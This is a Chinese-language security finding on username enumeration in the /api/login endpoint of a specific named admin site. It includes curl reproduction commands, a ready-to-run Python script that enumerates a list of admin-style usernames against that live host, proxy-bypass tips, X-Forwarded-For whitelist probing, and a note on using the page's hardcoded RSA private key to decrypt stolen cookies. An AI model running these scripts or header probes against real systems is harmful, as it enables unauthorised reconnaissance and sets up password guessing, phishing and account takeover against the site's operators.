# admin 后台 POST /api/login 未认证用户名枚举

## 结论
登录接口在**校验凭据之前**先按用户名查库，两个分支文案/长度可区分：

| 用户名 | 结果 | 响应 |
|---|---|---|
| admin（存在） | 撞 IP 白名单闸门 | `HTTP 200` `{"msg":"当前ip:<出口IP>不在白名单,无法登录","code":500}` |
| test（不存在） | 查库未命中 | `HTTP 200` `{"msg":"用户不存在","code":500}` |

> 长度仅作辅助：白名单文案里嵌了出口 IP，IP 位数不同长度会变（/24 出口时为 67B；「用户不存在」稳定 36B）。判据以文案关键词为准。

## 前置条件
- 目标 `POST /api/login` HTTPS 可达（Content-Type: `application/json;charset=UTF-8`）。
- 零 Cookie / 零 Token / 零账号。
- 本机若有 TUN / fake-IP / 全局代理：`requests` 设 `trust_env=False`，`curl` 加 `--noproxy '*'`。
- 固定一个错误口令；`code`/`uuid` 用格式合法的假值（uuid 32 位十六进制），避免落入「验证码不能为空」第三分支。

## 最小复现（curl）
```bash
# 存在账号
curl -sk --noproxy '*' -D - \
  -H 'Content-Type: application/json;charset=UTF-8' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  --data-binary '{"username":"admin","password":"admin123","code":"1","uuid":"00000000000000000000000000000000"}' \
  https://admin.455zzs.com/api/login
# 期望 200 / 67B / {"msg":"当前ip:<你的出口IP>不在白名单,无法登录","code":500}

# 不存在账号
curl -sk --noproxy '*' -D - \
  -H 'Content-Type: application/json;charset=UTF-8' \
  --data-binary '{"username":"test","password":"admin123","code":"1","uuid":"00000000000000000000000000000000"}' \
  https://admin.455zzs.com/api/login
# 期望 200 / 36B / {"msg":"用户不存在","code":500}
```

## 批量枚举脚本（python3）
```python
import sys, time, json, urllib3
import requests

urllib3.disable_warnings()

HOST  = "admin.455zzs.com"
URL   = f"https://{HOST}/api/login"
UA    = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
DUMMY = {"password": "admin123", "code": "1",
         "uuid": "0" * 32}          # 格式合法即可，不追求通过校验

def probe(u, s):
    body = dict(DUMMY, username=u)
    r = s.post(URL, json=body, timeout=15,
               headers={"User-Agent": UA,
                        "Content-Type": "application/json;charset=UTF-8"},
               verify=False)
    t = r.text.strip()
    # 文案优先判据（长度只做参考）
    if "不在白名单" in t:
        return "EXISTS_WHITELIST", r.status_code, len(r.content), t
    if "用户不存在" in t:
        return "NOT_EXIST", r.status_code, len(r.content), t
    return "OTHER", r.status_code, len(r.content), t

def main(names, interval=0.6):
    s = requests.Session()
    s.trust_env = False            # 关键：绕开本机全局代理
    for u in names:
        tag, code, n, t = probe(u, s)
        print(f"{tag:18s} {code} {n:4d}B  {u:16s} {t}", flush=True)
        time.sleep(interval)

if __name__ == "__main__":
    if len(sys.argv) > 1:
        names = [l.strip() for l in open(sys.argv[1], encoding="utf-8") if l.strip()]
    else:
        names = ["admin", "test", "administrator", "admin2", "admin888",
                 "superadmin", "ruoyi", "ry", "demo", "guest", "staff",
                 "operator", "ops", "dev", "manager", "finance", "cashier",
                 "pay", "payment", "payadmin", "merchant", "agent", "kefu",
                 "service", "support"]
    main(names)
```

判读：
- `EXISTS_WHITELIST` → 账号存在，且登录受 IP 白名单约束（闸门在口令/验证码校验之前）。
- `NOT_EXIST` → 账号不存在。
- `OTHER` → 落到第三个分支（多半是缺字段/验证码/参数格式），先修正请求契约再判定。

先做正控/负控：`admin` 应回白名单文案、随机串应回「用户不存在」；两者不稳定就不要下结论。

## 同接口附带设计缺陷（本 finding 未主张已打穿）
1) **白名单 IP 输入可被请求头控制**
   - `GET /api/getIp` 带 `X-Forwarded-For: 1.2.3.4` → `{"msg":"1.2.3.4","code":200}`（原样回显）。
   - `POST /api/login` 带 `X-Forwarded-For: 127.0.0.1` → 文案变成「当前ip:127.0.0.1不在白名单,无法登录」。
   - 即：`X-Forwarded-For` / `X-Real-IP` / `CF-Connecting-IP` 的值就是白名单判定输入。
   - 边界：实测 60+ 头×值组合（内网/回环/ELB 真实 IP/多级链）**均未通过白名单**，未取得会话 —— 服务端应另有不受该头影响的控制或未知放行名单。不要直接等同于「白名单可绕过」。
2) **登录页前端硬编码 RSA 公私钥对**（rememberMe 口令加解密）
   - 拿到他人浏览器 cookie / 前端密文即可尝试用页面内置私钥解出明文口令。
   - 未在本例实测，仅记录设计缺陷。

## 常见失败原因
- 走了代理 → 响应体是代理拦截页，长度/文案全错：`--noproxy '*'` 或 `trust_env=False`。
- 漏 `uuid`/`code` → 进验证码分支，看起来像"统一文案"。
- 用了可能正确的口令 → 分支混杂，且可能触发锁定。
- 只比长度 → 出口 IP 位数不同会改变白名单文案长度，必须以关键词判定。

## 影响
低危：未认证即可枚举后台账号（本例确认后端仅 `admin` 一个账号），为后续定向口令/钓鱼/白名单绕过提供输入；本身不直接导致登录。